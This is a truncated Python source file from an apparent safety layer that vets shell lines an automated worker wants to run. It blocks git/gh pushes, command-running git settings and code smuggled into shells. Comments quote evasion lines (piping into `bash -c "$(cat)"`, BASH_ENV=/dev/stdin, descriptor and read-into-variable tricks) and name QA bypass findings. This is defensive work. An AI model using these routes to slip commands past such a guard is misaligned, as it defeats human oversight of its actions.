    if not used or any(not known.get(variable) for variable in used):
        return None
    if made_up(VARIABLE_USE.sub("x", name)):
        return None
    names = [name]
    for variable in dict.fromkeys(used):
        names = [
            re.sub(rf"\$(?:\{{{variable}\}}|{variable}(?!\w))", lambda _, value=value: value, each)
            for each in names
            for value in known[variable]
        ][:MOST_NAMES]
    split = isinstance(name, Splitting)
    return [(each.split() or [""])[0] if split else each for each in names]


def runs_at(rest: tuple[str, ...], program: str | None = None) -> list[int]:
    """Where a command a runner runs is named in its words (COMMAND_RUNNERS, RUN_FIRST);
    `program`: program_of its name, when the caller has it."""
    program = program_of(rest[0]) if program is None else program
    if program in RUN_FIRST:  # (Past its options and their values: `uvx --from x[a] x`.)
        at = 1
        while at < len(rest) and rest[at][:1] == "-":
            at += 1 + (rest[at] in RUN_VALUED)
        return [at] if at < len(rest) else []
    after = COMMAND_RUNNERS.get(program, set())
    return [at + 1 for at, word in enumerate(rest[:-1]) if at and word in after]


def maybe_tool(
    words: Sequence[str],
    split: bool = False,
    named: bool = True,
    reads: ToolReads | None = None,
    start: int = 0,
) -> str | None:
    """Why a program that may be git or gh (its name a variable's, or found on a PATH the line
    makes that can't be read) may not run with these words (from `start`): gh's command that
    writes and would not run at once (GH_WRITES, or `api`'s), or git's push, a setting that runs
    a command (`-c`), or `config` that sets one; None for other words (`$P -m pip`, `$E
    --version`). `split`: the name may be several words: its next is any group's command that
    writes too. `named`: the program is a command's name (not a word of another's): a command
    word it can't read refuses too. `reads`: names_unread's, what it found from each word
    already (read once), and the words gh's readers may still be handed whole."""
    found: dict[tuple[int, bool, bool], str | None] = {} if reads is None else reads.found
    at, passed, reason = start, list[int](), None
    while at < len(words):
        if (at, split, named) in found:
            reason = found[at, split, named]
            break
        passed.append(at)
        word = words[at]
        at += 1
        if word in {"-c", "--config-env"} and at < len(words):
            key, given, value = words[at].partition("=")
            at += 1
            if given and GIT_KEY.fullmatch(key) and (reason := git_setting(key, value)):
                break
        elif word.startswith("--config-env="):
            reason = GIT_RUNS.format(key="--config-env")
            break
        elif word in TOOL_VALUED:
            at += 1
        elif word[:1] != "-":
            reason = tool_command(words, at, split, named, reads)
            break
    for each in passed:
        found[each, split, named] = reason
    return reason


def tool_command(
    words: Sequence[str], at: int, split: bool, named: bool, reads: ToolReads | None
) -> str | None:
    """maybe_tool's reading of the command word before `at` and the words after it."""
    command = words[at - 1]
    if made_up(command):
        return MAYBE_TOOL if named else None
    if command in {"push", "send-pack"} or (
        git_named(command) == "subtree" and pushed(words, at, reads)
    ):
        return MAYBE_TOOL
    if command == "config":
        return git_config_sets(words, at)
    writes = GH_WRITES.get(command)
    following = (
        next((words[each] for each in range(at, len(words)) if words[each][:1] != "-"), None)
        if writes
        else None
    )
    if command == "api" or (writes and following in writes):
        if reads is not None and not reads.handed(len(words) - at):
            return TOO_COMPLEX
        rest = list(words[at:])
        if command == "api":
            return MAYBE_TOOL if unlifted(lambda: gh_api_refusal(rest)) else None
        # (gh's command that runs at once may run so; one that waits for the owner's OK, or never
        # runs, is refused: its program may not be gh, and no OK is for a name not read.)
        return (
            MAYBE_TOOL
            if unlifted(lambda: gh_command([command, *rest], OWN_BRANCHES.get()))
            else None
        )
    if split and command not in PACKAGE_VERBS and any(command in g for g in GH_WRITES.values()):
        return MAYBE_TOOL
    return None


def pushed(words: Sequence[str], at: int, reads: ToolReads | None) -> bool:
    """Whether a command's words from `at` say `push` (a subtree's push), where names_unread asks
    once a command (ToolReads.pushes)."""
    if reads is None:
        return "push" in words[at:]
    if reads.pushes is None:
        reads.pushes = max((each for each, word in enumerate(words) if word == "push"), default=-1)
    return reads.pushes >= at


def path_folders(value: str, cwd: str) -> list[str] | None:
    """The folders a PATH a line gives holds, as the shell reads it there ($PATH, $HOME, $PWD
    and `~` put in); None when another variable or a substitution is in it."""
    current = os.environ.get("PATH", "")
    home = str(Path.home())
    for name, put in (("PATH", current), ("HOME", home), ("PWD", cwd)):
        value = value.replace("${" + name + "}", put).replace("$" + name, put)
    if UNSETTLED.search(value):
        return None
    folders = []
    for folder in value.split(os.pathsep):
        folder = home + folder[1:] if folder.startswith("~") else folder
        folders.append(str(Path(cwd) / folder) if folder else cwd)
    return folders


def assigned(words: Iterable[str]) -> dict[str, str]:
    """The variables assignments among these words set (`A=b`, `env A=b`, `export A=b`)."""
    found = {}
    for word in words:
        if isinstance(word, Assignment) or ASSIGNMENT.match(word):
            name, _, value = word.partition("=")
            found[name.rstrip("+")] = value
    return found


@functools.lru_cache(maxsize=4)
def installed_tools(
    path: str, minute: int
) -> tuple[tuple[str, str, tuple[int, int], int, str], ...]:
    """gh and git as a PATH finds them (read again each `minute`: an update moves them): each
    one's name, real file, file id, size and place. Whether another name in its folder runs too
    (shared_stub, a look through all of the folder) is asked only of one a file is (tool_of):
    on a runner whose /usr/bin holds gh, git and thousands more, each check of a line naming
    another program looked through it twice (0.1.73 RC5's CI, a line of finds)."""
    found = []
    for folder in path.split(os.pathsep):
        for tool in ("gh", "git"):
            place = Path(folder or ".") / tool
            try:
                status = place.stat()
            except OSError:
                continue
            if stat.S_ISREG(status.st_mode):
                identity = (status.st_dev, status.st_ino)
                found.append((tool, os.path.realpath(place), identity, status.st_size, str(place)))
    return tuple(found)


@functools.lru_cache(maxsize=8)
def stub_of(place: str, tool: str, minute: int) -> bool:
    """Whether gh or git found at `place` is a stub another name in its folder runs too
    (macOS's /usr/bin/git: one stub of Xcode's tools for git, python3, make…, which runs the
    tool its name says: under another, not git), asked again each `minute`."""
    try:
        status = Path(place).stat()
    except OSError:
        return False
    return shared_stub(Path(place), tool, status)


def shared_stub(place: Path, tool: str, status: os.stat_result) -> bool:
    """Whether another name in a tool's folder (not one of its own, `git-…`) is the same file,
    or a copy of it."""
    identity = (status.st_dev, status.st_ino)
    try:
        siblings = list(place.parent.iterdir())
    except OSError:
        return False
    for sibling in siblings:
        if sibling.name == tool or sibling.name.startswith(f"{tool}-"):
            continue
        try:
            other = sibling.stat()
        except OSError:
            continue
        if (other.st_dev, other.st_ino) == identity:
            return True
        if stat.S_ISREG(other.st_mode) and other.st_size == status.st_size:
            mine = file_digest(str(place), identity, status.st_size, status.st_mtime_ns)
            theirs = (other.st_dev, other.st_ino)
            if mine == file_digest(str(sibling), theirs, other.st_size, other.st_mtime_ns):
                return True
    return False


@functools.lru_cache(maxsize=16)
def file_digest(place: str, identity: tuple[int, int], size: int, changed: int) -> str:
    """A file's content's sha256 (once per file as it is: its id, size and change time)."""
    digest = hashlib.sha256()
    with Path(place).open("rb") as file:
        for chunk in iter(lambda: file.read(1 << 20), b""):
            digest.update(chunk)
    return digest.hexdigest()


def tool_of(place: str) -> str | None:
    """gh or git, when a file is the one a PATH finds (by its real file, its file id, or a copy
    of it); None otherwise."""
    try:
        status = Path(place).stat()
    except OSError:
        return None
    if not stat.S_ISREG(status.st_mode):
        return None
    real, identity = os.path.realpath(place), (status.st_dev, status.st_ino)
    minute = int(time.monotonic() // 60)
    for tool, tool_real, tool_identity, size, found in installed_tools(
        os.environ.get("PATH", ""), minute
    ):
        same = real == tool_real or identity == tool_identity
        if not same and size == status.st_size and size:
            changed = Path(tool_real).stat().st_mtime_ns
            mine = file_digest(real, identity, size, status.st_mtime_ns)
            same = mine == file_digest(tool_real, tool_identity, size, changed)
        if same and not stub_of(found, tool, minute):
            return tool
    return None


def found_as(name: str, cwd: str, folders: list[str] | None) -> str | None:
    """Where the shell finds a command's name: its path (from `cwd`), or a folder of the PATH
    (`folders`: the line's; else this process's)."""
    if "/" in name:
        return str(Path(cwd) / Path(name).expanduser())
    path = os.pathsep.join(folders) if folders is not None else os.environ.get("PATH", "")
    return shutil.which(name, path=path)


def gh_copied(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]], line: str,
              cwd: str) -> bool:  # fmt: skip
    """Whether a line copies or links gh or git (a path that is theirs, or what a lookup of
    them makes: `cp "$(command -v gh)" ./g`; the line read for one only where that matters)."""
    looked_up: bool | None = None
    looked: set[str] = set()  # (Each path looked up once: `cat` given thousands, 0.1.76.)
    for _, rest in commands:
        if not rest or program_of(rest[0]) not in TOOL_COPIERS:
            continue
        for word in rest[1:]:
            if word.startswith("-") and len(word) > 1:
                continue
            word = word.partition("=")[2] if word[:3] in {"if=", "of="} else word
            if UNSETTLED.search(word):
                if looked_up is None:
                    looked_up = bool(GH_LOOKUP.search(line))
                if looked_up or program_of(word) in {"gh", "git"}:
                    return True
                continue
            if program_of(word) in {"gh", "git"} and word.startswith(("/", "~")):
                return True
            if word in looked:
                continue
            if tool_of(str(Path(cwd) / Path(word).expanduser())):
                return True
            looked.add(word)
    return False


def renamed_or_unfound(
    commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]], cwd: str, own: frozenset[str]
) -> str | None:
    """gh or git found under another name (a link, a copy: tool_of), read as such (gh's words
    by gh_command; git's refused). A command on a PATH the line gives that the floor can't
    read (a variable in it), or that isn't found on it, may be either: read by what it is given
    (maybe_tool). Each name is looked up once a PATH, each file once, each PATH given read once
    (a line of thousands of `find`s, or of `PATH=/x:$PATH;`: 0.1.75 QA's M3)."""
    folders: list[str] | None = None
    unread = False
    places: dict[tuple[str, tuple[str, ...] | None], str | None] = {}
    tools: dict[str, str | None] = {}
    skipped: dict[str, bool] = {}  # (Each name's own reading once: a line of thousands.)
    paths: dict[str, list[str] | None] = {}

    def folders_given(value: str) -> list[str] | None:
        if value not in paths:
            paths[value] = path_folders(value, cwd)
        return paths[value]

    before = None
    for words, rest in commands:
        if words is before:
            continue  # (The same again, line_commands' one entry: its PATH, set already.)
        before = words
        given = assigned(words[: len(words) - len(rest)]) if len(words) > len(rest) else {}
        program = program_of(rest[0]) if rest else ""
        if not rest or program in {"export", "declare", "typeset", "readonly"}:
            given |= assigned(rest[1:])
            if "PATH" in given:
                folders = folders_given(given["PATH"])
                unread = folders is None
            continue
        here, unknown = folders, unread
        if "PATH" in given:
            here = folders_given(given["PATH"])
            unknown = here is None
        name = rest[0]
        if (skip := skipped.get(name)) is None:
            skip = skipped[name] = (
                made_up(name)
                or (name in BUILTINS and "/" not in name)
                or program in {"gh", "git"}  # (Read as gh and git are.)
            )
        if skip:
            continue
        key = (name, None if here is None else tuple(here))
        if key not in places:
            places[key] = found_as(name, cwd, here)
        place = places[key]
        if place is None or ("/" not in name and unknown):
            if (here is not None or unknown) and (
                reason := maybe_tool(list(rest[1:]), named=False)
            ):
                return reason
            if place is None:
                continue
        if place not in tools:
            tools[place] = tool_of(place)
        tool = tools[place]
        if tool == "gh" and (reason := gh_command(list(rest[1:]), own)):
            return reason
        if tool == "git":
            return GH_RENAMED
    return None


def fed_scripts(line: str, depth: int = 0, given: bool = False) -> list[str] | None:
    """What a line feeds a shell as code on the shell's own input: [] when nothing (a shell given
    a script, a file, or `-c` code, which is read as a line of its own; xargs' input to a
    shell's `-c` code, its arguments); a plain file's (`cat setup.sh | sh`: as `sh setup.sh`,
    what a file holds is not read here, SECURITY.md); a heredoc's body (`bash <<'EOF'`,
    `cat <<'EOF' | sh`: read as the lines the shell runs); None when anything else (a pipe from
    another program, a here-string, a process substitution, `source /dev/stdin`); in what it
    runs in turn too (`sh -c`, eval, a trap, substitutions), with the input of the command that
    runs it (`given`: one the line may feed, `| eval sh`, `| sh -c sh`, `| echo "$(sh)"`). Read
    once a line (scripts_fed)."""
    found = scripts_fed(line, depth, given)
    return None if found is None else list(found)


# Where a substitution stood in a line (without_substitutions' marks), and the mark scripts_fed
# puts after each MADE_UP: the number of its body (a private-use letter no line holds).
SUBSTITUTED = re.compile(r"\x00\x02|\x00(?![\U000f0000-\U000ffffd])|\$\x01(?:PWD|TOP)")
NUMBERED = re.compile(r"\x00([\U000f0000-\U000ffffd])")
MOST_NUMBERED = 0xFFFD
# Programs whose output a line evals to set its shell up (`eval "$(ssh-agent -s)"`, `eval
# "$(brew shellenv)"`): their own words (none: any), read as a script's are (0.1.82).
SETUP_GENERATORS = {
    "ssh-agent": frozenset(), "gpg-agent": frozenset(), "path_helper": frozenset(),
    "dircolors": frozenset(), "brew": frozenset({"shellenv"}),
    "pyenv": frozenset({"init", "virtualenv-init"}), "rbenv": frozenset({"init"}),
    "nodenv": frozenset({"init"}), "goenv": frozenset({"init"}), "jenv": frozenset({"init"}),
    "direnv": frozenset({"hook", "export"}), "fnm": frozenset({"env"}),
    "mise": frozenset({"activate", "env"}), "zoxide": frozenset({"init"}),
    "starship": frozenset({"init"}), "opam": frozenset({"env"}), "luarocks": frozenset({"path"}),
    "conda": frozenset({"shell.bash", "shell.zsh", "shell.posix", "shell.fish"}),
    "gh": frozenset({"completion"}),
}  # fmt: skip


def numbered(plain: str, count: int) -> str:
    """A line's text with the number of each substitution's body after its MADE_UP mark (made_code
    reads it back); as it was past MOST_NUMBERED of them."""
    if not count or count > MOST_NUMBERED:
        return plain
    numbers = iter(range(count))

    def mark(found: re.Match) -> str:
        number = next(numbers, None)
        if found[0] != MADE_UP or number is None:
            return found[0]
        return MADE_UP + chr(0xF0000 + number)

    return SUBSTITUTED.sub(mark, plain)


def made_code(text: str, inside: Sequence[str]) -> str | None:
    """Code a command runs whose command a substitution makes (names_made), as the floor reads it:
    each substitution's body (NUMBERED) put in as what it prints: one `echo`'s or `printf`'s
    (printed), a setup generator's or a `cat` of plain files' as a script's (nothing read); None
    where one can't be read, or a variable or a pattern still makes its command."""

    def put(found: re.Match) -> str:
        number = ord(found[1]) - 0xF0000
        made = body_printed(inside[number]) if number < len(inside) else None
        if made is None:
            raise ValueError(number)
        return made

    try:
        made = NUMBERED.sub(put, text)
    except ValueError:
        return None
    return None if MADE_UP in made or names_made(made) else made


@functools.lru_cache(maxsize=256)
def body_printed(body: str) -> str | None:
    """What a substitution's body prints as code: one `echo`'s or `printf`'s words (printed); ""
    for a setup generator (SETUP_GENERATORS) or a `cat` of plain files (a script's); None for any
    other."""
    parsed = shell_commands(marked(body), whole=True)
    if parsed is None or parsed[1]:
        return None
    commands = [words for _, words in parsed[0] if words]
    if len(commands) != 1 or any(isinstance(word, Redirecting) for word in commands[0]):
        return None
    words = commands[0]
    if (text := printed(words)) is not None:
        return text
    name = program_of(words[0])
    given = [word for word in words[1:] if not word.startswith("-")]
    if any(UNSETTLED.search(word) for word in words):
        return None
    if name in SETUP_GENERATORS and (
        not SETUP_GENERATORS[name] or (bool(given) and given[0] in SETUP_GENERATORS[name])
    ):
        return ""
    if (
        name == "cat"
        and given
        and all(PLAIN_NAME.fullmatch(f) and not device_path(f) for f in given)
    ):
        return ""
    return None


def may_name_shell(line: str) -> bool:
    """Whether a line may give a shell code to run, for a first look before scripts_fed parses
    it: it names a shell, `source`, `.`, a process substitution or a device (fed_named), at,
    batch or parallel, or may make a command's name where it feeds one (`| $SHELL`) or gives
    code (`eval "$(…)"`: FED_GIVEN)."""
    unquoted = squashed(line)
    made = NAME_MADE_HINT.search(line) is not None
    return (
        fed_named(unquoted)
        or FED_LATER_NAMED.search(unquoted) is not None
        or SHELL_STARTERS.search(unquoted) is not None
        or (made and (FED_INTO.search(line) is not None or FED_GIVEN.search(unquoted) is not None))
    )


# What starts a shell of its own given no command (`sudo -s`, `doas -s`, `script`): a first look.
SHELL_STARTERS = re.compile(r"(?<![\w.-])(?:sudo|doas|script)(?![\w.-])")
# Builtins that set variables to what they read of their input, with the one each sets given no
# name: a command named by one runs what the line read (`read c <<< '…'; $c`, 0.1.82).
INPUT_READERS = {"read": "REPLY", "mapfile": "MAPFILE", "readarray": "MAPFILE"}
INPUT_READ_HINT = re.compile(r"(?<![\w.-])(?:read|mapfile|readarray)(?![\w.-])")
# A variable a word uses, by its name (`$c`, `${c}`, `${c[0]}`, `${#c}`, `${!c}`).
VARIABLE_NAMED = re.compile(r"\$\{?[#!]?([A-Za-z_][A-Za-z0-9_]*)")
PLAIN_NAME_WORD = re.compile(r"[A-Za-z_][A-Za-z0-9_]*")


def read_into(words: Sequence[str]) -> set[str] | None:
    """The variables a `read`, `mapfile` or `readarray` sets (its words: INPUT_READERS), each
    name among them (an option's value too; zsh's `name?prompt`), or the one it sets given
    none; None where it may set one the floor can't name: a name or option the shell makes, or
    options run together (`-rp`), or code it runs (mapfile's `-C`)."""
    names: set[str] = set()
    for word in words[1:]:
        if UNSETTLED.search(word) or (word.startswith("-") and (len(word) > 2 or word == "-C")):
            return None
        name = word.split("?", 1)[0]
        if PLAIN_NAME_WORD.fullmatch(name):
            names.add(name)
    return names or {INPUT_READERS[program_of(words[0])]}


def reads_into(
    segments: Sequence[tuple[list[str], bool, bool, bool, bool, bool]],
) -> set[str] | None:
    """The variables a line's `read`, `mapfile` and `readarray` set (read_into), in any order of
    the line (a loop runs again); None where one may set any."""
    found: set[str] = set()
    for words, *_ in segments:
        rest, _ = unwrapped(redirection_free(words))
        if rest and program_of(rest[0]) in INPUT_READERS:
            names = read_into(rest)
            if names is None:
                return None
            found |= names
    return found


@functools.lru_cache(maxsize=32)
def scripts_fed(line: str, depth: int, given: bool = False) -> tuple[str, ...] | None:
    """fed_scripts' answer for a line, kept."""
    if depth > MOST_NESTED:
        return None
    if depth == 0 and not may_name_shell(line):
        return ()
    unheredoc, bodies = heredocs(line)
    plain, inside = without_substitutions(without_comments(unheredoc).replace("\\\n", ""))
    plain = numbered(plain, len(inside))
    try:
        tokens = shell_words(plain)
    except (ValueError, TooComplexError):
        return None if fed_named(squashed(line)) else ()
    segments: list[tuple[list[str], bool, bool, bool, bool, bool]] = []
    current: list[str] = []
    piped = written = later = wrapped = opens = False
    opened = ""  # (The separator before the command read now.)
    for token in [*tokens, Separator(";")]:
        if isinstance(token, Separator):
            last = current[-1] if current else ""
            redirected = (
                last[last.at :].strip("0123456789") if isinstance(last, Redirecting) else ""
            )
            process = token.startswith("(") and redirected == "<"  # (`<(…)`: a process's.)
            descriptor = token.startswith("&") and redirected == "<"  # (`<&3`, so split.)
            if process and assigned_process(last):
                return None  # (`BASH_ENV=<(…)`, `F=<(…)`: a file of code, by a name: 0.1.82.)
            opens = opens or descriptor_made(current, process)
            if current:
                segments.append((current, piped, process, written, later, descriptor))
                stated = current[:-1] if process else current  # (`<(`'s `<`: no input.)
                # (A group's or a compound command's own input, given after it, is that of all in
                # it, `{ sh; } <<< '…'`, `(sh) < <(…)`: GIVEN_CLOSERS; read for every command.)
                if opened.startswith(")") or current[0] in GIVEN_CLOSERS:
                    closed = stated[1:] if current[0] in GIVEN_CLOSERS else stated
                    wrapped = wrapped or own_input(closed, False)
                later = (  # (feeds_later's.)
                    later
                    or (piped and compound_start(current))
                    or stdin_replaced(current)
                    or (process and (piped or given or own_input(stated, False)))
                )
            # (What starts in `>(…)` reads what the command before writes there; what starts in
            # a subshell piped into, `| (…)`, `| time (…)`, that pipe; a shell after it there, or
            # in `>(…)` or a function's body, what it inherits: QA's E-4r on 0.1.81 RC4, E-4r2.)
            written = token.startswith("(") and writes_into(current)
            subshell = token.startswith("(") and piped and compound_start(current)
            later = later or written or subshell or "()" in token
            current, piped, opened = [], subshell or "|" in token.replace("||", ""), token
        else:
            current.append(token)
    found: list[str] = []
    printed_code: list[str] = []  # (Made code read as printed: one line of them, read once.)
    replaced = False  # (An `exec` in eval's code gave the shell's input: what follows reads it.)
    body_at = 0
    producer: tuple[list[str], list[str]] = ([], [])  # (The command before: its words, bodies.)
    fed_any = given or later or wrapped  # (What substitutions inherit: some input may be fed.)
    # (What the line's `read` and its kin set: a command named by one runs what it read.)
    read_names = reads_into(segments) if INPUT_READ_HINT.search(line) else set()
    for words, piped_in, process, written_in, later_in, descriptor in segments:
        redirections = [w[w.at :] for w in words if isinstance(w, Redirecting)]
        here_strings = any(r.lstrip("0123456789").startswith("<<<") for r in redirections)
        heredoc_count = sum(
            1 for r in redirections if "<<" in r and not r.lstrip("0123456789").startswith("<<<")
        )
        own_bodies = [body for body, _ in bodies[body_at : body_at + heredoc_count]]
        body_at += heredoc_count
        plain_words = redirection_free(words)
        if startup_fed(plain_words):
            return None  # (`BASH_ENV=/dev/stdin bash -c …`: 0.1.82.)
        rest, xargs = unwrapped(plain_words)
        coprocessed = coprocess(rest or plain_words)
        name = program_of(rest[0]) if rest else ""
        launched = None if name in FED_SHELLS | FED_LATER else slack_command(plain_words)
        if launched and launched[0]:
            rest, name = launched[0], program_of(launched[0][0])  # (`| caffeinate sh`: 0.1.82.)
        elif launched is not None and name == "script":
            rest, name = ["sh"], "sh"  # (`script` given no command runs a shell: 0.1.82.)
        fed = piped_in or bool(own_bodies) or here_strings
        kind, script = code_of(rest, fed, False)
        evaluated = name == "eval" and kind == "" and script is not None and eval_shell(script)
        if evaluated:
            kind, script = "stdin", None  # (`| eval sh`: as `| sh`, QA's E-4r2 on 0.1.81 RC5.)
        later_in = later_in or replaced
        if name in FED_LATER:
            kind = "stdin"  # (at and batch run their input later, as a shell reads it: 0.1.82.)
        shell = evaluated or (bool(rest) and (name in FED_SHELLS or rest[0] in {".", "source"}))
        if kind == "fed" or (process and shell):
            return None
        own = own_input(words[:-1] if process else words, piped_in)
        inherits = own or written_in or descriptor or later_in or given or wrapped
        fed_any = fed_any or inherits or process
        runs_code = shell or name in {"eval", "trap"} or kind == "stdin"
        reaches = later_in or given or wrapped  # (An input the line may feed, not its own.)
        if (
            (
                kind == "stdin"
                and (written_in or descriptor or from_descriptor(words) or (reaches and not own))
            )
            or coprocessed
            or (opens and runs_code)
            or (reaches and not own and bool(rest) and made_up(rest[0]))
            or (
                bool(rest)
                and made_up(rest[0])
                and (
                    read_names is None
                    or any(used[1] in read_names for used in VARIABLE_NAMED.finditer(rest[0]))
                )
            )
        ):
            # (What the line writes into `>(sh)`, to a coprocess: QA's E-4, E-4r; a descriptor
            # it opens on code it makes, then runs a shell, eval or a trap (`exec 3< <(…); bash <
            # "/dev/fd/$N"`), a command named by what it read, `| while read c; do $c; done`,
            # `read c <<< '…'; $c`: QA's E-4r2 on 0.1.81 RC5, its class.)
            return None
        if kind == "stdin" and fed and not xargs:
            if here_strings:
                return None
            if own_bodies and not piped_in:
                found += own_bodies  # (`bash <<'EOF'`: read as its lines.)
            elif piped_in and not own_bodies:
                words_before, bodies_before = producer
                if words_before[:1] != ["cat"]:
                    return None
                files = words_before[1:]
                if bodies_before and not files:
                    found += bodies_before  # (`cat <<'EOF' | sh`.)
                elif (
                    not files
                    or bodies_before
                    or not all(
                        PLAIN_NAME.fullmatch(f) and f[:1] != "-" and not device_path(f)
                        for f in files
                    )
                ):
                    return None
            else:
                return None
        producer = (redirection_free(words), own_bodies)
        replaced = replaced or (name == "eval" and script is not None and replaces_input(script))
        codes = [*([] if script is None else [script]), *inner_scripts(plain_words)]
        if launched and launched[0]:
            codes += inner_scripts(rest)  # (`flock /tmp/l -c '…'`: its shell's code too.)
        for text in codes:
            if inherits and MADE_UP in text:
                return None  # (Code a substitution makes of the input: `| bash -c "$(cat)"`.)
            if names_made(text):
                # (Code eval, a trap or a shell's `-c` runs whose command a substitution or a
                # variable makes: what one `echo` or `printf` prints read as it, a setup
                # generator's and a plain file's as a script's; else not read, 0.1.82.)
                made = made_code(text, inside)
                if made is None:
                    return None
                printed_code += [made] if made.strip() else []
                continue
            nested = fed_scripts(text, depth + 1, inherits)
            if nested is None:
                return None
            found += nested
    for body in inside:
        nested = fed_scripts(body, depth + 1, fed_any)
        if nested is None:
            return None
        found += nested
    return tuple([*found, "\n".join(dict.fromkeys(printed_code))] if printed_code else found)


def git_setting(key: str, value: str | None) -> str | None:
    """Why a worker may not set this git configuration: one that runs a command (GIT_RUN_KEYS)
    but one of GIT_PLAIN_RUNS given plain words (harmless_run), a `!` alias, or code from a file
    (GIT_FILE_KEYS); None when it may. `value` None: not known (`--config-env`)."""
    name = key.lower()
    if UNSETTLED.search(name):
        return GIT_RUNS.format(key=key)
    if GIT_FILE_KEYS.fullmatch(name):
        if (value or "").strip() in {"/dev/null", "never"}:
            return None
        return GIT_RUNS.format(key=key)
    if not GIT_RUN_KEYS.fullmatch(name):
        return None
    if value is None:
        return GIT_RUNS.format(key=key)
    plain = value.strip()
    if name.startswith(("alias.", "submodule.")):
        return GIT_RUNS.format(key=key) if plain.startswith("!") else None
    if name.startswith("credential."):
        return None if plain.split(" ", 1)[0] in GIT_HELPERS else GIT_RUNS.format(key=key)
    if (name == "core.fsmonitor" or name.startswith("pager.")) and plain.lower() in TRUE | FALSE:
        return None
    return None if harmless_run(plain) else GIT_RUNS.format(key=key)


def harmless_run(value: str) -> bool:
    """A command git may run of its configuration: one of GIT_PLAIN_RUNS, its words plain (no
    variable, substitution, separator or redirection; naming neither git nor gh)."""
    if UNSETTLED.search(value) or any(mark in value for mark in ";&|<>\n"):
        return False
    try:
        words = shell_words(value)
    except (ValueError, TooComplexError):
        return False
    if not words or GH_NAMED.search(value) or re.search(r"\bgit\b", value, re.IGNORECASE):
        return False
    return program_of(words[0]) in GIT_PLAIN_RUNS


def git_configured(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]]) -> str | None:
    """Why git may not run with the settings a line gives by variables (GIT_CONFIG_COUNT, and a
    GIT_CONFIG_KEY_n and GIT_CONFIG_VALUE_n for each): None where the line writes them all out, each
    once, and each is one of GIT_PLAIN_KEYS; any it sets or names in another way may be another."""
    given: dict[str, str] = {}
    for words, rest in commands:
        if names_made_up(program_of(rest[0]) if rest else "", list(rest[1:])):
            return GIT_RUNS.format(key="GIT_CONFIG_COUNT")
        for word in words:
            if "GIT_CONFIG" not in word.upper():
                continue
            name, _, value = word.partition("=")
            plain = GIT_CONFIG_PAIR.fullmatch(name) and not UNSETTLED.search(value)
            if not plain or given.setdefault(name, value) != value:
                return GIT_RUNS.format(key="GIT_CONFIG_COUNT")
    count = given.get("GIT_CONFIG_COUNT", "")
    if not re.fullmatch(r"[0-9]{1,2}", count):
        return GIT_RUNS.format(key="GIT_CONFIG_COUNT")
    for at in range(int(count)):
        key = given.get(f"GIT_CONFIG_KEY_{at}", "")
        if f"GIT_CONFIG_VALUE_{at}" not in given or not GIT_PLAIN_KEYS.fullmatch(key.lower()):
            return GIT_RUNS.format(key=key or f"GIT_CONFIG_KEY_{at}")
    return None


GIT_CONFIG_PAIR = re.compile(r"GIT_CONFIG_(?:COUNT|(?:KEY|VALUE)_[0-9]+)")
# git's settings that run nothing and change neither where it pushes nor what a push updates: what
# the floor reads of `-c` for those, it doesn't read of these variables.
GIT_PLAIN_KEYS = re.compile(
    r"safe\.(?:barerepository|directory)|user\.(?:name|email)|init\.defaultbranch|advice\.\w+"
    r"|color\.[\w.]+|core\.(?:quotepath|autocrlf|filemode|longpaths|precomposeunicode)"
)


def git_runs(
    commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]], check: Callable[[str], str | None]
) -> str | None:
    """Git configuration a line sets that runs a command (git_setting, harmless_run): by `git
    config`, `-c`, `--config-env`, or git's variables set for git or exported before it
    (GIT_RUN_VARIABLES; git_configured; GIT_FILE_VARIABLES: but /dev/null). An editor set for
    this git only (GIT_EDITORS, `-c core.editor`) is read as a line of the line's own (`check`):
    `GIT_SEQUENCE_EDITOR="sed -i …" git rebase -i` runs, as `sed -i …` would."""
    exported: dict[str, str] = {}
    before = configured = None  # (git_configured's answer, once for the line.)
    for words, rest in commands:
        if words is before:
            continue  # (The same again, line_commands' one entry: what it exports, exported.)
        before = words
        given = assigned(words[: len(words) - len(rest)])
        if not rest or program_of(rest[0]) in {"export", "declare", "typeset", "readonly"}:
            exported |= given | (assigned(rest[1:]) if rest else {})
            continue
        if program_of(rest[0]) != "git":
            continue
        for name, value in (exported | given).items():
            if name in GIT_EDITORS and (reason := check(value)):
                return reason
            if name in GIT_RUN_VARIABLES - GIT_EDITORS and not harmless_run(value):
                return GIT_RUNS.format(key=name)
            if name == "GIT_CONFIG_COUNT" or name.startswith("GIT_CONFIG_KEY_"):
                if configured is None:
                    configured = git_configured(commands) or ""
                if configured:
                    return configured
            elif name in GIT_FILE_VARIABLES and value.strip() != "/dev/null":
                return GIT_RUNS.format(key=name)
        at, command = 1, None
        while at < len(rest):
            word = rest[at]
            at += 1
            if word == "-c" and at < len(rest):
                key, given_value, value = rest[at].partition("=")
                at += 1
                if reason := git_once(key, value if given_value else "true", check):
                    return reason
            elif word.startswith("--config-env"):
                setting = word.partition("=")[2] or (rest[at] if at < len(rest) else "")
                at += not word.partition("=")[2]
                if reason := git_setting(setting.partition("=")[0], None):
                    return reason
            elif word in GIT_VALUED:
                at += 1
            elif not word.startswith("-"):
                command = word
                break
        if command == "config" and (reason := git_config_sets(list(rest[at:]))):
            return reason
    return None


def git_once(key: str, value: str, check: Callable[[str], str | None]) -> str | None:
    """Why `git -c key=value` may not run (git_runs): an editor it runs for this git is read as a
    line (`check`); any other setting as git_setting reads it."""
    if key.lower() in {"core.editor", "sequence.editor"}:
        return check(value)
    return git_setting(key, value)


def git_config_sets(words: Sequence[str], start: int = 0) -> str | None:
    """Why `git config <words>` (from `start`) may not run: it sets what git_setting refuses, or
    opens git's configuration in an editor. Read up to its third word but options (`set k v`)."""
    positional, options, at = [], set(), start
    while at < len(words) and len(positional) < 3:
        word = words[at]
        at += 1
        if word.startswith("-") and len(word) > 1 and not positional[1:]:
            name = word.partition("=")[0]
            options.add(name)
            at += name in GIT_CONFIG_VALUED and "=" not in word
            continue
        positional.append(word)
    if options & {"-e", "--edit"} or positional[:1] == ["edit"]:
        return GIT_RUNS.format(key="git config --edit")
    if positional[:1] == ["set"]:
        positional = positional[1:]
    elif (positional[:1] and positional[0] in GIT_CONFIG_COMMANDS) or options & GIT_CONFIG_READS:
        return None
    if len(positional) < 2:
        return None
    return git_setting(positional[0], positional[1])


@functools.lru_cache(maxsize=16)
def spoken(command: str) -> str:
    """A line's words but those of a command that only prints or searches text (TEXT_ONLY) whose
